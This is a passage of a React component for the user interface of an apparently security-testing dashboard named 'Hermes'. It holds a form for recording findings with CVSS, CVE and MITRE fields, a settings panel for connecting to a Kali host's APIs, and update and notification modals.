                          <div style={{flex:2,minWidth:200}}><span style={{fontSize:9,color:'#334455'}}>RISK: </span><span style={{fontSize:10,color:'#ffd740'}}>{tip.risk}</span></div>
                          <div style={{flex:2,minWidth:200}}><span style={{fontSize:9,color:'#334455'}}>FIX: </span><span style={{fontSize:10,color:'#00ff88'}}>{tip.fix}</span></div>
                          <div style={{flex:2,minWidth:200}}><span style={{fontSize:9,color:'#334455'}}>ASD: </span><span style={{fontSize:10,color:'#ffaa00'}}>{tip.asd}</span></div>
                        </div>
                      </div>
                    )}
                  </div>
                );
              })}
            </div>

            {/* Add finding form */}
            <div style={{background:BG3,border:`1px solid #7c4dff40`,borderRadius:8,padding:16}}>
              <div style={{fontSize:11,color:'#b39ddb',letterSpacing:2,marginBottom:12}}>ADD FINDING</div>
              <div style={{display:'grid',gridTemplateColumns:'repeat(auto-fill,minmax(200px,1fr))',gap:10,marginBottom:10}}>
                {[['title','Title (required)'],['tool','Tool'],['target','Target'],['cvss','CVSS Score'],['cve','CVE'],['mitre','MITRE ATT&CK']].map(([k,lbl])=>(
                  <div key={k}>
                    <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>{lbl.toUpperCase()}</div>
                    <input value={newFinding[k]||''} onChange={e=>setNewFinding(f=>({...f,[k]:e.target.value}))}
                      style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12,fontFamily:'monospace'}}/>
                  </div>
                ))}
                <div>
                  <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>SEVERITY</div>
                  <select value={newFinding.severity} onChange={e=>setNewFinding(f=>({...f,severity:e.target.value}))}
                    style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12}}>
                    {['CRITICAL','HIGH','MEDIUM','LOW','INFO'].map(s=><option key={s}>{s}</option>)}
                  </select>
                </div>
                <div>
                  <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>STATUS</div>
                  <select value={newFinding.status} onChange={e=>setNewFinding(f=>({...f,status:e.target.value}))}
                    style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12}}>
                    {['Open','In Progress','Fixed','Accepted'].map(s=><option key={s}>{s}</option>)}
                  </select>
                </div>
                <div>
                  <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>IMPACT (1-5)</div>
                  <select value={newFinding.impact} onChange={e=>setNewFinding(f=>({...f,impact:parseInt(e.target.value)}))}
                    style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12}}>
                    {[1,2,3,4,5].map(n=><option key={n}>{n}</option>)}
                  </select>
                </div>
                <div>
                  <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>LIKELIHOOD (1-5)</div>
                  <select value={newFinding.likelihood} onChange={e=>setNewFinding(f=>({...f,likelihood:parseInt(e.target.value)}))}
                    style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12}}>
                    {[1,2,3,4,5].map(n=><option key={n}>{n}</option>)}
                  </select>
                </div>
              </div>
              {[['description','Description'],['evidence','Evidence / Proof of Concept'],['recommendation','Recommendation']].map(([k,lbl])=>(
                <div key={k} style={{marginBottom:10}}>
                  <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>{lbl.toUpperCase()}</div>
                  <textarea value={newFinding[k]||''} onChange={e=>setNewFinding(f=>({...f,[k]:e.target.value}))} rows={2}
                    style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12,fontFamily:'monospace',resize:'vertical'}}/>
                </div>
              ))}
              <button onClick={()=>{
                if(!newFinding.title.trim()) return;
                setReportFindings(fs=>[...fs,{...newFinding}]);
                setNewFinding({title:'',severity:'HIGH',status:'Open',tool:'Manual',target:'',description:'',evidence:'',recommendation:'',mitre:'',cvss:'',cve:'',impact:3,likelihood:2});
                addLog(`[REPORT] Finding added: ${newFinding.title} (${newFinding.severity})`);
              }} style={{background:'rgba(124,77,255,.2)',border:`1px solid #7c4dff`,color:'#b39ddb',padding:'8px 20px',borderRadius:6,cursor:'pointer',fontSize:12,fontWeight:700,letterSpacing:1}}>
                + ADD FINDING
              </button>
            </div>
          </div>
        </div>
      )}

      {/* ── TELEGRAM CONNECT MODAL ───────────────────────── */}
      {showTelegram && <TelegramConnect onClose={()=>setShowTelegram(false)} />}

      {/* ── CONNECTION SETTINGS PANEL ────────────────────── */}
      {showConnection && (
        <div style={{position:'fixed',inset:0,background:'rgba(0,0,0,.7)',zIndex:900,display:'flex',alignItems:'center',justifyContent:'center'}} onClick={()=>setShowConnection(false)}>
          <div style={{background:'#090d18',border:'1px solid #1a2840',borderRadius:10,padding:28,width:420,maxWidth:'95vw',fontFamily:'monospace'}} onClick={e=>e.stopPropagation()}>
            <div style={{color:'#00cfff',fontSize:13,letterSpacing:2,marginBottom:16}}>🔌 CONNECTION SETTINGS</div>
            <div style={{color:'#778899',fontSize:11,marginBottom:16,lineHeight:1.6}}>
              Running Hermes on <strong style={{color:'#c8d8e8'}}>Windows or Mac</strong>?<br/>
              Enter your Kali VPS IP or hostname so the dashboard connects to your remote sandbox.
            </div>
            <div style={{marginBottom:12}}>
              <div style={{color:'#445566',fontSize:10,letterSpacing:1,marginBottom:4}}>API HOST (Kali IP or hostname)</div>
              <input
                value={apiHostInput}
                onChange={e=>setApiHostInput(e.target.value)}
                placeholder="http://127.0.0.1  or  http://192.168.1.50  or  http://your-kali.example.com"
                style={{width:'100%',boxSizing:'border-box',background:'#0d1525',border:'1px solid #1a2840',color:'#c8d8e8',padding:'8px 10px',borderRadius:4,fontSize:11,fontFamily:'monospace',outline:'none'}}
              />
              <div style={{color:'#445566',fontSize:9,marginTop:4}}>No port needed — ports 7788, 7789, 7790 are added automatically</div>
            </div>
            {apiTestResult && (
              <div style={{marginBottom:12,padding:'6px 10px',borderRadius:4,background: apiTestResult==='ok'?'#00ff8818':apiTestResult==='fail'?'#ff446618':'#00cfff18',border:`1px solid ${apiTestResult==='ok'?'#00ff88':apiTestResult==='fail'?'#ff4466':'#00cfff'}`,color:apiTestResult==='ok'?'#00ff88':apiTestResult==='fail'?'#ff4466':'#00cfff',fontSize:11}}>
                {apiTestResult==='testing' && '⏳ Testing connection...'}
                {apiTestResult==='ok' && '✅ Connected! All APIs reachable.'}
                {apiTestResult==='fail' && '❌ Cannot reach APIs. Check the host and that ./start-apis.sh is running on your Kali.'}
              </div>
            )}
            <div style={{display:'flex',gap:8,marginTop:4}}>
              <button onClick={async()=>{
                setApiTestResult('testing');
                const h = apiHostInput.replace(/\/$/,'');
                try {
                  const r = await fetch(`${h}:7788/health`,{signal:AbortSignal.timeout(4000)});
                  setApiTestResult(r.ok ? 'ok' : 'fail');
                } catch(e){ setApiTestResult('fail'); }
              }} style={{flex:1,background:'#0d1525',border:'1px solid #1a2840',color:'#00cfff',padding:'7px 0',borderRadius:4,cursor:'pointer',fontSize:11,fontFamily:'monospace'}}>
                🔍 Test Connection
              </button>
              <button onClick={()=>{
                const h = apiHostInput.replace(/\/$/,'');
                localStorage.setItem('hermes_api_host', h);
                setApiHost(h);
                setShowConnection(false);
                window.location.reload();
              }} style={{flex:1,background:'#00cfff18',border:'1px solid #00cfff',color:'#00cfff',padding:'7px 0',borderRadius:4,cursor:'pointer',fontSize:11,fontFamily:'monospace',fontWeight:'bold'}}>
                💾 Save & Reload
              </button>
            </div>
            <div style={{marginTop:16,borderTop:'1px solid #1a2840',paddingTop:12}}>
              <div style={{color:'#445566',fontSize:10,letterSpacing:1,marginBottom:8}}>QUICK SELECT</div>
              <div style={{display:'flex',flexWrap:'wrap',gap:6}}>
                {[
                  {label:'🖥 Local (Kali running here)', val:'http://127.0.0.1'},
                  {label:'🌐 Custom VPS / Remote Kali', val:''},
                ].map(opt=>(
                  <button key={opt.val} onClick={()=>{ if(opt.val) setApiHostInput(opt.val); }} style={{background:apiHostInput===opt.val?'#00cfff18':'transparent',border:`1px solid ${apiHostInput===opt.val?'#00cfff':'#1a2840'}`,color:apiHostInput===opt.val?'#00cfff':'#445566',padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:10,fontFamily:'monospace'}}>
                    {opt.label}
                  </button>
                ))}
              </div>
              <div style={{color:'#445566',fontSize:10,marginTop:12,lineHeight:1.6}}>
                <strong style={{color:'#778899'}}>On your Kali VPS, also run:</strong><br/>
                <code style={{color:'#00cfff'}}>./start-apis.sh</code> — starts all APIs<br/>
                <code style={{color:'#00cfff'}}>cd dashboard && npm start</code> — open dashboard locally only
              </div>
            </div>
          </div>
        </div>
      )}

      {/* ── HELP & FEEDBACK MODAL ────────────────────────── */}
      {showSandbox && <SandboxManager onClose={()=>setShowSandbox(false)} />}
      {showHelp && <HelpManual onClose={()=>setShowHelp(false)} />}


      {/* ── INSTALL GUIDE MODAL ──────────────────────────── */}
      {showInstall && <InstallGuide onClose={()=>setShowInstall(false)} />}

      {/* ── AI PROVIDER SETTINGS MODAL ───────────────────── */}
      {showAISettings && <AIProviderSettings onClose={()=>setShowAISettings(false)} />}

      {/* ── UPDATE MODAL ─────────────────────────────────── */}
      {updateModal && (
        <div style={{position:'fixed',inset:0,background:'rgba(0,0,0,.85)',zIndex:1000,display:'flex',alignItems:'center',justifyContent:'center',padding:20}}>
          <div style={{background:'#090d18',border:`1px solid ${updateState==='done'?'#00ff88':'#00cfff'}`,borderRadius:12,width:'100%',maxWidth:640,maxHeight:'80vh',display:'flex',flexDirection:'column',overflow:'hidden'}}>
            {/* Modal header */}
            <div style={{background:'#0a0f1e',borderBottom:`1px solid ${BORDER}`,padding:'14px 20px',display:'flex',alignItems:'center',justifyContent:'space-between'}}>
              <div>
                <div style={{color:'#00cfff',fontFamily:'monospace',fontWeight:700,fontSize:13,letterSpacing:2}}>
                  {updateState==='done'?'✅ UPDATE COMPLETE':'🔄 SYSTEM UPDATE'}
                </div>
                <div style={{color:'#445566',fontFamily:'monospace',fontSize:9,marginTop:2}}>
                  CVEs · CISA KEV · MITRE ATT&CK · Tool Versions · Dashboard
                </div>
              </div>
              <div style={{display:'flex',gap:8,alignItems:'center'}}>
                {(updateState==='idle'||updateState==='done'||updateState==='error') && (
                  <button onClick={runSystemUpdate}
                    style={{background:'linear-gradient(135deg,#00cfff33,#7c4dff33)',border:'1px solid #00cfff',color:'#00cfff',padding:'5px 12px',borderRadius:4,cursor:'pointer',fontSize:10,fontFamily:'monospace',fontWeight:700}}>
                    ↻ Run Again
                  </button>
                )}
                <button onClick={()=>setUpdateModal(false)}
                  style={{background:'transparent',border:`1px solid ${BORDER}`,color:'#445566',padding:'5px 10px',borderRadius:4,cursor:'pointer',fontSize:12}}>
                  ✕
                </button>
              </div>
            </div>
            {/* Progress steps */}
            <div style={{padding:'10px 20px',borderBottom:`1px solid ${BORDER}`,display:'flex',gap:8,flexWrap:'wrap'}}>
              {['CVE Feed','CISA KEV','MITRE ATT&CK','Tool Versions','Dashboard'].map((step,i)=>{
                const done = updateLog.some(l=>l.msg.includes(`[${i+1}/5]`) && updateLog.indexOf(l) < updateLog.length-1)
                             || (updateState==='done');
                const active = updateLog.some(l=>l.msg.includes(`[${i+1}/5]`)) && !done;
                return (
                  <div key={step} style={{display:'flex',alignItems:'center',gap:4,fontSize:9,fontFamily:'monospace',
                    color: done?'#00ff88': active?'#ffd740':'#334455'}}>
                    <span>{done?'✓': active?'●':'○'}</span>
                    <span>{step}</span>
                  </div>
                );
              })}
            </div>
            {/* Log output */}
            <div style={{flex:1,overflowY:'auto',padding:'12px 20px',fontFamily:'monospace',fontSize:11}}>
              {updateLog.length===0 && (
                <div style={{color:'#334455',textAlign:'center',paddingTop:20}}>Waiting to start...</div>
              )}
              {updateLog.map((entry,i)=>(
                <div key={i} style={{color:entry.color||'#c8d8e8',lineHeight:1.7}}>
                  <span style={{color:'#334455',fontSize:9,marginRight:8}}>{entry.ts}</span>
                  {entry.msg}
                </div>
              ))}
              {(updateState==='checking'||updateState==='updating') && (
                <div style={{color:'#ffd740',animation:'blink 1s step-end infinite'}}>▌</div>
              )}
            </div>
            {/* Footer */}
            {updateState==='done' && (
              <div style={{background:'rgba(0,255,136,.06)',borderTop:`1px solid #00ff8833`,padding:'12px 20px',display:'flex',alignItems:'center',justifyContent:'space-between',gap:12}}>
                <span style={{color:'#00ff88',fontFamily:'monospace',fontSize:10}}>✅ Code & feeds updated — {lastUpdated}</span>
                <div style={{display:'flex',gap:8}}>
                  <button onClick={()=>window.location.reload()}
                    style={{background:'linear-gradient(135deg,#003322,#005533)',border:`2px solid #00ff88`,color:'#00ff88',padding:'7px 18px',borderRadius:5,cursor:'pointer',fontSize:11,fontWeight:900,fontFamily:'monospace',letterSpacing:1,boxShadow:'0 0 12px #00ff8855'}}>
                    🔄 RELOAD APP
                  </button>
                  <button onClick={()=>setUpdateModal(false)}
                    style={{background:'transparent',border:`1px solid #334455`,color:'#445566',padding:'7px 14px',borderRadius:5,cursor:'pointer',fontSize:11,fontFamily:'monospace'}}>
                    CLOSE
                  </button>
                </div>
              </div>
            )}
          </div>
        </div>
      )}

      {/* ── TOAST NOTIFICATION ───────────────────────────── */}
      {toast && (
        <div style={{
          position:'fixed',bottom:28,right:24,zIndex:2000,
          background:'#090d18',border:`1px solid ${toast.color}`,
          borderRadius:8,padding:'12px 20px',
          fontFamily:'monospace',fontSize:12,color:toast.color,
          boxShadow:`0 0 20px ${toast.color}44`,
          animation:'slideIn .3s ease',
          display:'flex',alignItems:'center',gap:10,
        }}>
          {toast.msg}
          <button onClick={()=>setToast(null)} style={{background:'transparent',border:'none',color:'#445566',cursor:'pointer',fontSize:12}}>✕</button>
        </div>
      )}

      <style>{`
        @keyframes spin { from{transform:rotate(0deg)} to{transform:rotate(360deg)} }
        @keyframes blink { 0%,100%{opacity:1} 50%{opacity:0} }
        @keyframes slideIn { from{transform:translateY(20px);opacity:0} to{transform:translateY(0);opacity:1} }
        @keyframes pulse { 0%,100%{opacity:1;transform:scale(1)} 50%{opacity:0.4;transform:scale(0.8)} }
      `}</style>
    </div>
  );
}
